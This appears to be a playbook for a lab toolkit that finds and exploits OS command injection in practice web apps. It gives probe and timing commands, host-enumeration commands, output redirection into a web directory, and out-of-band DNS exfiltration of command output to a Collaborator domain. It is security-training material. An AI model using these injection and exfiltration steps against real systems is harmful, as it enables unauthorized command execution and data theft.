# OS command injection

Run `probe` once against the real request and read the raw responses, then branch on what you see:

```
python -m lib.cmdi.probe <lab-url> --path /product/stock --param storeId --base 1 --cmd whoami --body productId=1&storeId=1
```

- a separator's response shows the command output → non-blind → (1)
- nothing echoed (blank / unchanged / error)       → blind     → (2)

`data/separators.json` is the breakout syntax it iterates (both Unix and Windows). The OS
command is not iterated: it is `--cmd`, defaulting to `whoami`; swap it to enumerate the host.

| purpose | Linux | Windows |
| --- | --- | --- |
| current user | `whoami` | `whoami` |
| OS | `uname -a` | `ver` |
| network config | `ifconfig` | `ipconfig /all` |
| connections | `netstat -an` | `netstat -an` |
| processes | `ps -ef` | `tasklist` |

## (1) non-blind

Read output directly; re-run with the command you want:

```
python -m lib.cmdi.probe <lab-url> --path /product/stock --param storeId --base 1 --cmd 'uname -a' --body productId=1&storeId=1
```

## (2) blind

No output echoed. Try each channel the lab allows:

```
# time delay: the winning separator delays ~10s
python -m lib.cmdi.timing <lab-url> --path /feedback/submit --param email --base x --cmd 'sleep 10' --body 'csrf=CSRF&name=x&email=x&subject=x&message=x'

# output redirection: writable dir + a file-read endpoint to read the output back
python -m lib.cmdi.redirect <lab-url> --path /feedback/submit --param email --base x --cmd whoami --body 'csrf=CSRF&name=x&email=x&subject=x&message=x' --outdir /var/www/images --file output.txt --read-path /image --read-param filename

# out-of-band: DNS lookup to a Collaborator domain (add --data whoami to exfiltrate output as a subdomain)
python -m lib.cmdi.oob <lab-url> <collaborator-domain> --path /feedback/submit --param email --base x --body 'csrf=CSRF&name=x&email=x&subject=x&message=x'
```

Paste the lab's real request into `--path`/`--param`/`--body` and the CSRF token into `--body`.
